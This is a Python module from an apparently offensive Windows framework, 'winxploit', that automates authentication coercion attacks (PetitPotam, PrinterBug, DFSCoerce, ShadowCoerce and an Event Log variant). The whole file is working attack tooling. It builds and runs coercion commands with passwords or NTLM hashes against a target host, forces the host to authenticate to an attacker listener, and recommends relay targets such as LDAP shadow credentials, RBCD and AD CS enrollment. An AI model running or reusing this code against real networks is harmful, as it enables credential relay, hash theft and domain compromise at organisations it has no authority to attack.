"""
winxploit.modules.ad.coercion - Authentication Coercion
========================================================

Forces a target machine to authenticate to an attacker-controlled
listener using various Windows RPC-based coercion techniques:

- **PetitPotam** (MS-EFSR) -- Abuses the Encrypting File System Remote
  Protocol to trigger NTLM authentication via ``EfsRpcOpenFileRaw``.
- **PrinterBug** (MS-RPRN) -- Abuses the Print Spooler service to
  trigger authentication via ``RpcRemoteFindFirstPrinterChangeNotification``.
- **DFSCoerce** (MS-DFSNM) -- Abuses the Distributed File System
  Namespace Management Protocol.
- **ShadowCoerce** (MS-FSRVP) -- Abuses the File Server VSS Agent
  Service (Shadow Copy management).

The coerced NTLM authentication is typically relayed to a target
service (LDAP, HTTP, SMB) using an NTLM relay tool such as
``ntlmrelayx.py``, or captured for cracking.

**OPSEC Considerations**:

- Each coercion technique uses a different RPC interface; some are more
  heavily monitored than others (PrinterBug is well-known).
- PetitPotam has specific patches (CVE-2021-36942 and CVE-2022-26925).
- The coerced authentication is visible in network traffic as NTLM
  negotiation from the target to the attacker's listener.
- Defender for Identity (MDI) detects certain coercion patterns.

**Prerequisites**:

- Valid domain credentials (some techniques work without authentication).
- Network access to the target on the relevant RPC ports (445, 135+dynamic).
- A listener (ntlmrelayx, Responder, etc.) ready on the attacker host.

MITRE ATT&CK:
    - T1187 (Forced Authentication)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import uuid
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# RPC interface UUIDs for each technique
_EFSR_UUID = "c681d488-d850-11d0-8c52-00c04fd90f7e"   # MS-EFSR
_RPRN_UUID = "12345678-1234-abcd-ef00-0123456789ab"   # MS-RPRN
_DFSNM_UUID = "4fc742e0-4a10-11cf-8273-00aa004ae673"  # MS-DFSNM
_FSRVP_UUID = "a8e0653c-2744-4389-a61d-7373df8b2292"  # MS-FSRVP

# RPC interface UUID for MS-EVEN
_EVEN_UUID = "82273fdc-e32a-18c3-3f78-827929dc23ea"  # MS-EVEN (Eventlog)

# Patch KB mappings for OS-version-aware detection
_PATCH_KB: dict[str, dict[str, Any]] = {
    "CVE-2021-36942": {
        "description": "PetitPotam unauthenticated variant",
        "date": "2021-08",
        "kbs": ["KB5005565", "KB5005566", "KB5005568", "KB5005613"],
    },
    "CVE-2022-26925": {
        "description": "PetitPotam authenticated variant hardened",
        "date": "2022-05",
        "kbs": ["KB5013941", "KB5013942", "KB5013943", "KB5013944"],
    },
    "DFSCoerce": {
        "description": "DFS coercion patched",
        "date": "2022-06",
        "kbs": ["KB5014692", "KB5014697", "KB5014699", "KB5014702"],
    },
}

# Technique metadata
_TECHNIQUES: dict[str, dict[str, Any]] = {
    "petitpotam": {
        "name": "PetitPotam (MS-EFSR)",
        "interface": _EFSR_UUID,
        "pipe": r"\pipe\efsrpc",
        "alt_pipes": [r"\pipe\lsarpc", r"\pipe\samr", r"\pipe\lsass", r"\pipe\netlogon"],
        "function": "EfsRpcOpenFileRaw",
        "port": 445,
        "cve": "CVE-2021-36942",
        "description": "EFS Remote Protocol coercion via EfsRpcOpenFileRaw",
        "patched": True,
        "unauthenticated": True,
        "required_service": "EFS",
        "patch_kbs": _PATCH_KB.get("CVE-2021-36942", {}).get("kbs", []),
    },
    "printerbug": {
        "name": "PrinterBug (MS-RPRN)",
        "interface": _RPRN_UUID,
        "pipe": r"\pipe\spoolss",
        "alt_pipes": [],
        "function": "RpcRemoteFindFirstPrinterChangeNotificationEx",
        "port": 445,
        "cve": None,
        "description": "Print Spooler notification coercion",
        "patched": False,
        "unauthenticated": False,
        "required_service": "Spooler",
        "patch_kbs": [],
    },
    "dfscoerce": {
        "name": "DFSCoerce (MS-DFSNM)",
        "interface": _DFSNM_UUID,
        "pipe": r"\pipe\netdfs",
        "alt_pipes": [],
        "function": "NetrDfsRemoveStdRoot / NetrDfsAddStdRoot",
        "port": 445,
        "cve": None,
        "description": "DFS Namespace Management Protocol coercion",
        "patched": False,
        "unauthenticated": False,
        "required_service": "DFS",
        "patch_kbs": _PATCH_KB.get("DFSCoerce", {}).get("kbs", []),
    },
    "shadowcoerce": {
        "name": "ShadowCoerce (MS-FSRVP)",
        "interface": _FSRVP_UUID,
        "pipe": r"\pipe\FssagentRpc",
        "alt_pipes": [],
        "function": "IsPathShadowCopied / IsPathSupported",
        "port": 445,
        "cve": None,
        "description": "File Server VSS Agent coercion",
        "patched": False,
        "unauthenticated": False,
        "required_service": "FSRVP",
        "patch_kbs": [],
    },
    "cheeseounce": {
        "name": "CheeseOunce (MS-EVEN)",
        "interface": _EVEN_UUID,
        "pipe": r"\pipe\eventlog",
        "alt_pipes": [],
        "function": "ElfrOpenBELW / ElfrRegisterEventSourceW",
        "port": 445,
        "cve": None,
        "description": "Event Log service coercion via MS-EVEN",
        "patched": False,
        "unauthenticated": False,
        "required_service": "EventLog",
        "patch_kbs": [],
    },
}


class CoercionModule(BaseModule):
    """Force target machines to authenticate to an attacker-controlled
    listener using RPC-based authentication coercion techniques.

    Supports PetitPotam, PrinterBug, DFSCoerce, and ShadowCoerce, as
    well as an ``all`` mode that tries each technique in sequence.

    Typical usage::

        use ad/coercion
        set RHOST 10.0.0.1
        set LISTENER 10.0.0.50
        set LISTENER_PORT 80
        set TECHNIQUE petitpotam
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/coercion"
    description = (
        "Authentication coercion -- PetitPotam, PrinterBug, DFSCoerce, "
        "ShadowCoerce -- force targets to authenticate to attacker listener"
    )
    authors = [
        "topotam (PetitPotam)",
        "Lee Christensen (@tifkin_)",
        "Filip Dragovic (DFSCoerce)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1187/",
        "https://github.com/topotam/PetitPotam",
        "https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py",
        "https://github.com/Wh04m1001/DFSCoerce",
        "https://github.com/ShutdownRepo/ShadowCoerce",
    ]
    mitre_attack = ["T1187"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "RPC traffic to target (port 445/135+dynamic)",
        "NTLM authentication from target to attacker listener",
        "Windows Security Event ID 4624 (Logon) on attacker if captured",
        "Potential MDI / EDR detection of coercion patterns",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP or hostname to coerce",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="LISTENER",
            description="Attacker listener IP address (where auth is sent)",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="LISTENER_PORT",
            description="Attacker listener port",
            option_type=OptionType.PORT,
            required=True,
            default=80,
        )
        self.register_option(
            name="TECHNIQUE",
            description="Coercion technique to use",
            option_type=OptionType.ENUM,
            required=True,
            default="petitpotam",
            choices=["petitpotam", "printerbug", "dfscoerce", "shadowcoerce", "cheeseounce", "all"],
        )
        self.register_option(
            name="DOMAIN",
            description="Target domain (optional, for authenticated coercion)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username (optional, for authenticated coercion)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="PASSWORD",
            description="Password (optional)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (optional)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="SMB_PORT",
            description="SMB port on the target",
            option_type=OptionType.PORT,
            required=True,
            default=445,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check which coercion techniques are available on the target."""
        rhost = self.get_option("RHOST")
        technique = self.get_option("TECHNIQUE")
        smb_port = self.get_option("SMB_PORT")

        # Verify SMB port is open
        smb_ok = await self._check_port(session, rhost, smb_port)
        if not smb_ok:
            return CheckResult.not_vulnerable(
                details=f"SMB port {smb_port} not reachable on {rhost}",
            )

        # Check available RPC interfaces
        techniques_to_check = (
            list(_TECHNIQUES.keys()) if technique == "all"
            else [technique]
        )

        available: list[str] = []
        for tech in techniques_to_check:
            pipe_ok = await self._check_named_pipe(
                session, rhost, smb_port, _TECHNIQUES[tech]["pipe"],
            )
            if pipe_ok:
                available.append(tech)

        if available:
            names = ", ".join(_TECHNIQUES[t]["name"] for t in available)
            return CheckResult.likely_vulnerable(
                confidence=0.8,
                details=f"Available coercion techniques on {rhost}: {names}",
            )

        return CheckResult(
            vulnerable=False,
            confidence=0.6,
            details=(
                f"No coercion named pipes accessible on {rhost} "
                f"(services may be disabled or pipes filtered)"
            ),
        )

    async def run(self, session: Any) -> ModuleResult:
        """Execute authentication coercion against the target."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []

        rhost = self.get_option("RHOST")
        listener = self.get_option("LISTENER")
        listener_port = self.get_option("LISTENER_PORT")
        technique = self.get_option("TECHNIQUE")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        smb_port = self.get_option("SMB_PORT")

        output_lines.append("=" * 72)
        output_lines.append("  Authentication Coercion")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target:    {rhost}:{smb_port}")
        output_lines.append(f"  Listener:  {listener}:{listener_port}")
        output_lines.append(f"  Technique: {technique}")
        if domain and username:
            output_lines.append(f"  Auth:      {domain}\\{username}")
        else:
            output_lines.append("  Auth:      Unauthenticated")
        output_lines.append("")

        output_lines.append(
            "[!] Ensure your listener (ntlmrelayx/Responder) is running "
            f"on {listener}:{listener_port}"
        )
        output_lines.append("")

        # Pre-flight: check listener reachability
        listener_ok = await self._check_listener_reachable(
            session, listener, listener_port,
        )
        if not listener_ok:
            output_lines.append(
                f"[!] WARNING: Listener at {listener}:{listener_port} "
                f"does not appear to be reachable. Coercion will proceed "
                f"but captured authentication may be lost."
            )
            output_lines.append("")

        try:
            techniques_to_run = (
                list(_TECHNIQUES.keys()) if technique == "all"
                else [technique]
            )

            results: list[dict[str, Any]] = []

            for tech in techniques_to_run:
                tech_info = _TECHNIQUES[tech]
                output_lines.append(
                    f"[*] Attempting {tech_info['name']} ..."
                )
                output_lines.append(
                    f"    Interface: {tech_info['interface']}"
                )
                output_lines.append(
                    f"    Pipe:      {tech_info['pipe']}"
                )
                output_lines.append(
                    f"    Function:  {tech_info['function']}"
                )

                coerce_result = await self._execute_coercion(
                    session, tech, rhost, smb_port, listener, listener_port,
                    domain, username, password, ntlm_hash,
                )

                results.append(coerce_result)

                if coerce_result["success"]:
                    output_lines.append(
                        f"[+] {tech_info['name']}: SUCCESS -- "
                        f"coercion triggered, check your listener"
                    )
                else:
                    output_lines.append(
                        f"[-] {tech_info['name']}: FAILED -- "
                        f"{coerce_result.get('error', 'unknown error')}"
                    )

                # Try alternate pipes if primary fails
                if not coerce_result["success"] and tech_info.get("alt_pipes"):
                    for alt_pipe in tech_info["alt_pipes"]:
                        output_lines.append(
                            f"[*]   Trying alternate pipe: {alt_pipe}"
                        )
                        alt_result = await self._execute_coercion_pipe(
                            session, tech, rhost, smb_port, listener,
                            listener_port, domain, username, password,
                            ntlm_hash, alt_pipe,
                        )
                        if alt_result["success"]:
                            output_lines.append(
                                f"[+]   SUCCESS via {alt_pipe}"
                            )
                            results[-1] = alt_result
                            break
                        else:
                            output_lines.append(
                                f"[-]   FAILED via {alt_pipe}"
                            )

                output_lines.append("")

            # Determine overall success
            any_success = any(r["success"] for r in results)
            successful_techniques = [
                r["technique"] for r in results if r["success"]
            ]

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            output_lines.append("=" * 72)
            output_lines.append("  COERCION RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(
                f"  Techniques attempted: {len(results)}"
            )
            output_lines.append(
                f"  Successful:          {len(successful_techniques)}"
            )
            if successful_techniques:
                output_lines.append(
                    f"  Working techniques:  {', '.join(successful_techniques)}"
                )
            output_lines.append("")
            output_lines.append("  If authentication was coerced, check your listener for:")
            output_lines.append(f"    - Net-NTLMv2 hash from {rhost}")
            output_lines.append("    - NTLM relay to target service")
            output_lines.append("  Recommended relay targets:")
            output_lines.append("    - LDAP/LDAPS for shadow credentials or RBCD")
            output_lines.append("    - HTTP for AD CS certificate enrollment")
            output_lines.append("=" * 72)

            if not any_success:
                return ModuleResult.failure(
                    error="All coercion techniques failed",
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Coercion failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "listener": f"{listener}:{listener_port}",
                "techniques_attempted": len(results),
                "techniques_succeeded": len(successful_techniques),
                "successful_techniques": successful_techniques,
                "results": results,
            },
            mitre_techniques_used=["T1187"],
            next_recommended=[
                "ad/shadow_credentials",
                "ad/delegation",
                "ad/acl_abuse",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers -- network / exec
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(self, session: Any, host: str, port: int) -> bool:
        """Return ``True`` if *host*:*port* is reachable."""
        try:
            stdout, _, rc = await self._exec(
                session,
                f"powershell -NoProfile -Command "
                f"\"(Test-NetConnection -ComputerName {host} -Port {port} "
                f"-WarningAction SilentlyContinue).TcpTestSucceeded\"",
            )
            return rc == 0 and stdout.strip().lower() == "true"
        except Exception:
            return False

    async def _check_named_pipe(
        self, session: Any, host: str, port: int, pipe: str,
    ) -> bool:
        """Check if a named pipe is accessible on the target."""
        # Use smbclient or rpcclient to check pipe accessibility
        pipe_clean = pipe.lstrip("\\").replace("pipe\\", "")
        cmd = f"rpcclient -U '' -N //{host} -c 'queryinterface {pipe_clean}' 2>/dev/null"
        try:
            stdout, _, rc = await self._exec(session, cmd)
            return rc == 0 or "error" not in stdout.lower()
        except Exception:
            return False

    # ======================================================================
    # Internal helpers -- coercion execution
    # ======================================================================

    async def _execute_coercion(
        self,
        session: Any,
        technique: str,
        rhost: str,
        smb_port: int,
        listener: str,
        listener_port: int,
        domain: str | None,
        username: str | None,
        password: str | None,
        ntlm_hash: str | None,
    ) -> dict[str, Any]:
        """Execute a coercion technique against the target."""
        tech_info = _TECHNIQUES[technique]
        return await self._execute_coercion_pipe(
            session, technique, rhost, smb_port, listener, listener_port,
            domain, username, password, ntlm_hash, tech_info["pipe"],
        )

    async def _execute_coercion_pipe(
        self,
        session: Any,
        technique: str,
        rhost: str,
        smb_port: int,
        listener: str,
        listener_port: int,
        domain: str | None,
        username: str | None,
        password: str | None,
        ntlm_hash: str | None,
        pipe: str,
    ) -> dict[str, Any]:
        """Execute a coercion technique through a specific named pipe."""
        # Build UNC path correctly from components -- do NOT strip
        # backslashes with .replace()
        share_name = uuid.uuid4().hex[:8]
        listener_unc = f"\\\\{listener}\\{share_name}"

        if technique == "petitpotam":
            return await self._coerce_petitpotam(
                session, rhost, listener_unc, listener, domain, username,
                password, ntlm_hash, pipe,
            )
        elif technique == "printerbug":
            return await self._coerce_printerbug(
                session, rhost, listener, domain, username, password,
                ntlm_hash,
            )
        elif technique == "dfscoerce":
            return await self._coerce_dfscoerce(
                session, rhost, listener_unc, listener, domain, username,
                password, ntlm_hash,
            )
        elif technique == "shadowcoerce":
            return await self._coerce_shadowcoerce(
                session, rhost, listener_unc, listener, domain, username,
                password, ntlm_hash,
            )
        elif technique == "cheeseounce":
            return await self._coerce_cheeseounce(
                session, rhost, listener_unc, listener, domain, username,
                password, ntlm_hash,
            )
        else:
            return {
                "success": False,
                "technique": technique,
                "error": f"Unknown technique: {technique}",
            }

    async def _coerce_petitpotam(
        self,
        session: Any,
        rhost: str,
        listener_unc: str,
        listener_ip: str,
        domain: str | None,
        username: str | None,
        password: str | None,
        ntlm_hash: str | None,
        pipe: str,
    ) -> dict[str, Any]:
        """Execute PetitPotam (MS-EFSR) coercion."""
        safe_rhost = sanitize_command_arg(rhost)
        safe_listener = sanitize_command_arg(listener_ip)

        auth_parts: list[str] = []
        if domain and username:
            safe_domain = sanitize_command_arg(domain)
            safe_username = sanitize_command_arg(username)
            auth = f"{safe_domain}/{safe_username}"
            if password:
                safe_password = sanitize_command_arg(password)
                auth += f":{safe_password}"
            auth_parts.append(auth)
        else:
            auth_parts.append("''")

        cmd_parts = ["petitpotam.py"]
        if ntlm_hash:
            safe_hash = sanitize_command_arg(ntlm_hash)
            cmd_parts.append(f"-hashes {self._normalize_ntlm_hash(safe_hash)}")
        if pipe != _TECHNIQUES["petitpotam"]["pipe"]:
            cmd_parts.append(f"-pipe {pipe}")
        # Build the listener argument correctly -- petitpotam.py expects
        # the listener IP/hostname, NOT a mangled UNC path
        cmd_parts.extend([safe_listener, safe_rhost])
        if auth_parts:
            cmd_parts.insert(1, auth_parts[0])

        cmd = " ".join(cmd_parts)
        stdout, stderr, rc = await self._exec(session, cmd)

        success = (
            rc == 0
            or "attack worked" in stdout.lower()
            or "triggered" in stdout.lower()
            or "successfully" in stdout.lower()
        )

        return {
            "success": success,
            "technique": "petitpotam",
            "pipe": pipe,
            "output": stdout,
            "error": stderr if not success else "",
        }

    async def _coerce_printerbug(
        self,
        session: Any,
        rhost: str,
        listener: str,
        domain: str | None,
        username: str | None,
        password: str | None,
        ntlm_hash: str | None,
    ) -> dict[str, Any]:
        """Execute PrinterBug (MS-RPRN) coercion."""
        if not domain or not username:
            return {
                "success": False,
                "technique": "printerbug",
                "error": "PrinterBug requires authenticated access (set DOMAIN/USERNAME)",
            }

        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_rhost = sanitize_command_arg(rhost)
        safe_listener = sanitize_command_arg(listener)

        auth = f"{safe_domain}/{safe_username}"
        if password:
            safe_password = sanitize_command_arg(password)
            auth += f":{safe_password}"

        cmd_parts = ["printerbug.py", auth, safe_rhost, safe_listener]
        if ntlm_hash:
            safe_hash = sanitize_command_arg(ntlm_hash)
            cmd_parts.append(f"-hashes {self._normalize_ntlm_hash(safe_hash)}")

        cmd = " ".join(cmd_parts)
        stdout, stderr, rc = await self._exec(session, cmd)

        success = (
            rc == 0
            or "triggered" in stdout.lower()
            or "done" in stdout.lower()
        )

        return {
            "success": success,
            "technique": "printerbug",
            "output": stdout,
            "error": stderr if not success else "",
        }

    async def _coerce_dfscoerce(
        self,
        session: Any,
        rhost: str,
        listener_unc: str,
        listener_ip: str,
        domain: str | None,
        username: str | None,
        password: str | None,
        ntlm_hash: str | None,
    ) -> dict[str, Any]:
        """Execute DFSCoerce (MS-DFSNM) coercion."""
        if not domain or not username:
            return {
                "success": False,
                "technique": "dfscoerce",
                "error": "DFSCoerce requires authenticated access (set DOMAIN/USERNAME)",
            }

        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_rhost = sanitize_command_arg(rhost)
        safe_listener = sanitize_command_arg(listener_ip)

        cmd_parts = [
            "dfscoerce.py",
            "-d", safe_domain,
            "-u", safe_username,
        ]
        if password:
            safe_password = sanitize_command_arg(password)
            cmd_parts.extend(["-p", safe_password])
        if ntlm_hash:
            safe_hash = sanitize_command_arg(ntlm_hash)
            cmd_parts.extend(["-hashes", self._normalize_ntlm_hash(safe_hash)])
        # Pass listener IP directly -- tools expect the IP, not a
        # broken UNC path
        cmd_parts.extend([safe_listener, safe_rhost])

        cmd = " ".join(cmd_parts)
        stdout, stderr, rc = await self._exec(session, cmd)

        success = (
            rc == 0
            or "triggered" in stdout.lower()
            or "success" in stdout.lower()
        )

        return {
            "success": success,
            "technique": "dfscoerce",
            "output": stdout,
            "error": stderr if not success else "",
        }

    async def _coerce_shadowcoerce(
        self,
        session: Any,
        rhost: str,
        listener_unc: str,
        listener_ip: str,
        domain: str | None,
        username: str | None,
        password: str | None,
        ntlm_hash: str | None,
    ) -> dict[str, Any]:
        """Execute ShadowCoerce (MS-FSRVP) coercion."""
        if not domain or not username:
            return {
                "success": False,
                "technique": "shadowcoerce",
                "error": "ShadowCoerce requires authenticated access (set DOMAIN/USERNAME)",
            }

        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_rhost = sanitize_command_arg(rhost)
        safe_listener = sanitize_command_arg(listener_ip)

        cmd_parts = [
            "shadowcoerce.py",
            "-d", safe_domain,
            "-u", safe_username,
        ]
        if password:
            safe_password = sanitize_command_arg(password)
            cmd_parts.extend(["-p", safe_password])
        if ntlm_hash:
            safe_hash = sanitize_command_arg(ntlm_hash)
            cmd_parts.extend(["-hashes", self._normalize_ntlm_hash(safe_hash)])
        # Pass listener IP directly -- tools expect the IP, not a broken
        # UNC path
        cmd_parts.extend([safe_listener, safe_rhost])

        cmd = " ".join(cmd_parts)
        stdout, stderr, rc = await self._exec(session, cmd)

        success = (
            rc == 0
            or "triggered" in stdout.lower()
            or "success" in stdout.lower()
        )

        return {
            "success": success,
            "technique": "shadowcoerce",
            "output": stdout,
            "error": stderr if not success else "",
        }

    async def _coerce_cheeseounce(
        self,
        session: Any,
        rhost: str,
        listener_unc: str,
        listener_ip: str,
        domain: str | None,
        username: str | None,
        password: str | None,
        ntlm_hash: str | None,
    ) -> dict[str, Any]:
        """Execute CheeseOunce (MS-EVEN) coercion.

        Abuses the Event Log Remoting Protocol (MS-EVEN) to force
        authentication to an attacker-controlled listener.
        """
        if not domain or not username:
            return {
                "success": False,
                "technique": "cheeseounce",
                "error": "CheeseOunce requires authenticated access (set DOMAIN/USERNAME)",
            }

        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_rhost = sanitize_command_arg(rhost)
        safe_listener = sanitize_command_arg(listener_ip)

        # CheeseOunce uses rpcclient-style or custom Impacket script
        cmd_parts = [
            "cheeseounce.py",
            "-d", safe_domain,
            "-u", safe_username,
        ]
        if password:
            safe_password = sanitize_command_arg(password)
            cmd_parts.extend(["-p", safe_password])
        if ntlm_hash:
            safe_hash = sanitize_command_arg(ntlm_hash)
            cmd_parts.extend(["-hashes", self._normalize_ntlm_hash(safe_hash)])
        cmd_parts.extend([safe_listener, safe_rhost])

        cmd = " ".join(cmd_parts)
        stdout, stderr, rc = await self._exec(session, cmd)

        success = (
            rc == 0
            or "triggered" in stdout.lower()
            or "success" in stdout.lower()
        )

        return {
            "success": success,
            "technique": "cheeseounce",
            "output": stdout,
            "error": stderr if not success else "",
        }

    # ======================================================================
    # Internal helpers -- pre-flight checks
    # ======================================================================

    async def _check_listener_reachable(
        self, session: Any, listener: str, listener_port: int,
    ) -> bool:
        """Verify that the listener is reachable from the attacker host.

        Performs a quick TCP connect check to ensure the relay/capture
        tool is actually running before triggering coercion.
        """
        try:
            # Use bash to check if the port is open on the listener
            stdout, _, rc = await self._exec(
                session,
                f"bash -c 'echo > /dev/tcp/{sanitize_command_arg(listener)}/{int(listener_port)}' 2>/dev/null",
            )
            return rc == 0
        except Exception:
            return False

    async def _check_service_running(
        self, session: Any, rhost: str, service_name: str,
        domain: str | None, username: str | None,
        password: str | None, ntlm_hash: str | None,
    ) -> bool | None:
        """Check if a Windows service is running on the target.

        Returns ``True`` if running, ``False`` if stopped, ``None`` if
        the check could not be performed.
        """
        safe_rhost = sanitize_command_arg(rhost)
        safe_service = sanitize_command_arg(service_name)

        auth_parts: list[str] = []
        if domain and username:
            safe_domain = sanitize_command_arg(domain)
            safe_username = sanitize_command_arg(username)
            auth = f"{safe_domain}/{safe_username}"
            if password:
                auth += f":{sanitize_command_arg(password)}"
            auth_parts.append(auth)

        # Use rpcclient or smbclient to query the service
        if auth_parts:
            cmd = (
                f"rpcclient -U {auth_parts[0]} //{safe_rhost} "
                f"-c 'queryservice {safe_service}' 2>/dev/null"
            )
        else:
            cmd = (
                f"rpcclient -U '' -N //{safe_rhost} "
                f"-c 'queryservice {safe_service}' 2>/dev/null"
            )
        try:
            stdout, _, rc = await self._exec(session, cmd)
            if "running" in stdout.lower():
                return True
            if "stopped" in stdout.lower():
                return False
        except Exception:
            pass
        return None

    # ======================================================================
    # Internal helpers -- utility
    # ======================================================================

    @staticmethod
    def _normalize_ntlm_hash(ntlm_hash: str) -> str:
        """Ensure the NTLM hash is in ``LM:NT`` format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash
